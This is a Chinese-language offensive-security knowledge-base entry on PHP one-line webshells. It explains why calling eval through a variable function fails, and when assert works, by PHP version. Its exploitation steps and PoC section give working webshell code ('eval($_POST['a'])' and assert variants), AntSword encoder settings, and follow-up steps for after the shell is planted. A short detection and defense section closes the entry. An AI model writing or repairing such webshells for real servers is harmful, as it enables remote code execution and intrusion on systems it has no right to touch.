---
id: web-php-rce-webshell-eval-assert-variable-function-version
title: PHP 一句话木马 eval/assert 可变函数调用限制：eval 为语言构造器不可变调用，assert 自 7.1 起禁止字符串参数动态断言，按 PHP 版本改写马体
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-eval-assert-variable-function-version
tags:
- php
- webshell
- eval
- assert
- variable-function
- language-construct
- php-version
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1258
  verified_at: '2026-12-14T16:12:32+08:00'
  notes: 已对照原文与 1 张图片核对：eval 为语言构造器不可被可变函数调用（PHP5/7 报 Call to undefined function eval）、assert 在 PHP5/7.0 可用字符串断言、PHP7.1+ 动态字符串断言报 Cannot call assert() with string argument dynamically、蚁剑用 assert 需 base64 编码，均与原文实测一致；PHP8.0 移除字符串断言与 zend.assertions=-1 为补充的正确文档事实。原文未标注组件受影响版本，未设 affected_versions；dedup 除自身外均为 related 非同链。
url: /docs/web/php/rce/web-php-rce-webshell-eval-assert-variable-function-version/
draft: false
kb_aliases:
- 一句话木马连不上
- Call to undefined function eval
- Cannot call assert with string argument dynamically
- eval 不是函数
- assert 语言构造器
- 可变函数调用 eval
- 蚁剑 assert base64
---

## 一句话结论

形如 `$a="eval"; $a($_POST['a']);` 的一句话木马在任何 PHP 版本都无法执行：`eval` 是语言构造器而不是函数，可变函数（变量后加括号）只会在函数表中查找同名函数，直接报 `Call to undefined function eval()`；把执行函数换成 `assert` 在 PHP 5.x/7.0 可用（字符串参数按代码求值），但 PHP 7.1 起禁止字符串参数的动态断言（`Cannot call assert() with string argument dynamically`），正确写法是按版本直接调用 `eval($_POST['a'])`，或仅在 PHP≤7.0 使用 assert、在蚁剑等工具中使用 assert 时配合 base64 编码。

## 原理

- **可变函数只查函数表**：PHP 允许 `$a(...)` 按变量值查找同名函数并调用，但该机制不适用于语言构造器。`eval`、`echo`、`print`、`unset`、`isset`、`empty`、`include`、`require` 以及 PHP 7.1 起的 `assert` 都是语言构造器，不进入函数表，因此 `$a="eval"; $a($code);` 会报函数未定义：PHP 5 为 `Fatal error: Call to undefined function eval()`，PHP 7 为 `Uncaught Error: Call to undefined function eval()`。
- **网传变形未经验证**：不少"一句话变形"文章把 `assert` 的写法直接换成 `eval`，但 assert 变形之所以能工作，是因为它在旧版本中仍是函数；换成 eval 后因语言构造器不可变调用而必然失败，并非 PHP 版本或环境问题。
- **assert 的版本边界**：PHP 5.x 与 7.0 中 `assert('代码')` 会把字符串当 PHP 代码求值，且可被可变函数调用，等价于 eval 的代码执行 sink（PHP 文档标 7.0.0 起 assert 已列为语言构造器，但实测 7.0 仍可执行字符串断言）；PHP 7.1 起动态调用并传入字符串参数触发 Warning `Cannot call assert() with string argument dynamically`，不再执行；PHP 8.0 起字符串断言彻底不再求值。此外 `zend.assertions=-1`（生产环境常见）时 assert 完全不执行，即使版本合适也不能用。
- **为什么整条链成立**：马体能否执行取决于 PHP 引擎对"语言构造器 vs 函数"的调用规则，攻击者必须按目标 PHP 版本选择执行方式；直接调用 `eval($_POST['a'])` 始终有效，因为 eval 本来就只能以语言构造形式使用。
- **蚁剑兼容做法**：原文实测蚁剑可以用 assert，但编码方式要使用 base64——即让 assert 收到 base64 解码后的字符串（直接调用而非可变函数调用），避开动态字符串断言限制并降低明文特征。

## 触发条件

- 已通过文件上传、文件写入、日志包含等方式落下一句话木马，但连接器访问时报错或无法执行命令。
- 马体使用可变函数形式（`$a="eval"; $a(...)`）或依赖 assert 字符串断言。
- 目标 PHP 版本与马体写法不匹配：eval 变体在任何版本失败；assert 变体在 PHP 7.1+ 失败（8.0+ 彻底移除字符串求值）。

## 利用步骤

1. 访问木马观察报错：出现 `Call to undefined function eval()` 说明马体以可变函数调用了 eval，该写法任何版本都不可用。
2. 改为直接调用形式：`<?php eval($_POST['a']);?>`；eval 只能直接调用，不能用变量保存函数名后调用。
3. 若必须使用 assert：目标为 PHP≤7.0 时可用 `$a="assert"; $a($_POST['a']);` 或直接 `assert($_POST['a'])`；PHP 7.1+ 不要使用字符串参数动态断言。
4. 使用蚁剑等工具时，执行函数选 assert 需把编码器设置为 base64（assert 直接接收 base64 解码后的字符串），eval 模式则使用工具默认编码。
5. 落马后先执行 `phpinfo()` 或 `phpversion()` 确认版本与 `zend.assertions` 配置，再决定马体写法。

## PoC

```php
<?php eval($_POST['a']); ?>           // 正确：eval 直接调用，任何 PHP 版本可用
<?php assert($_POST['a']); ?>         // 仅 PHP<=7.0 可靠；7.1+ 字符串断言废弃，8.0 移除
<?php $a="eval"; $a($_POST['a']); ?>  // 错误：Call to undefined function eval()
```

```text
PHP 5.x : Fatal error: Call to undefined function eval() in ... on line 3
PHP 7.x : Uncaught Error: Call to undefined function eval() in ...
PHP 7.1+（assert 动态字符串）: Warning: Cannot call assert() with string argument dynamically
```

## 变体与关联

- 变体：执行函数换成 `system`/`passthru`/`call_user_func` 等真正的函数时可被可变函数调用，但这些函数受 `disable_functions` 约束，而 eval 作为语言构造器不受其限制。
- 变体：assert 在 PHP 7.2 起字符串断言标记废弃、8.0 移除，且 `zend.assertions=-1` 时完全不执行，生产环境优先使用 eval 直接调用。
- 关联：[[web-php-rce-webshell-strrot13-explode-class-assert-evasion]]（assert 字符串断言 + ROT13 免杀，PHP 5.5 实测）、[[web-php-rce-no-alnum-self-increment-variable-function]]（可变函数与自增构造函数名执行命令）、[[web-php-rce-webshell-reflection-class-constant-function-name-evasion]]（函数名常量/反射形式的 webshell 变形）。
- 边界：PHP 8.0+ 无字符串断言；目标禁用 eval 需靠 WAF/查杀而非 disable_functions；马体可用不代表权限足够，仍需后续提权与横向。

## 检测与防御

- 检测：文件内容出现 `eval($_POST/...`、`assert($_POST/...`、可变函数拼接敏感函数名等特征；错误日志中的 `Call to undefined function eval` 与 `Cannot call assert() with string argument dynamically` 可作为攻击者试马失败的信号。
- 防御：`disable_functions` 无法禁用 eval/assert 这类语言构造器，应依靠 WAF 规则、文件完整性监控与 webshell 查杀；生产环境设置 `zend.assertions=-1` 关闭断言；限制上传目录执行权限。
- 加固：上传接口做白名单与内容检测；对 Web 目录做只读挂载与变更告警；定期扫描异常 PHP 文件。
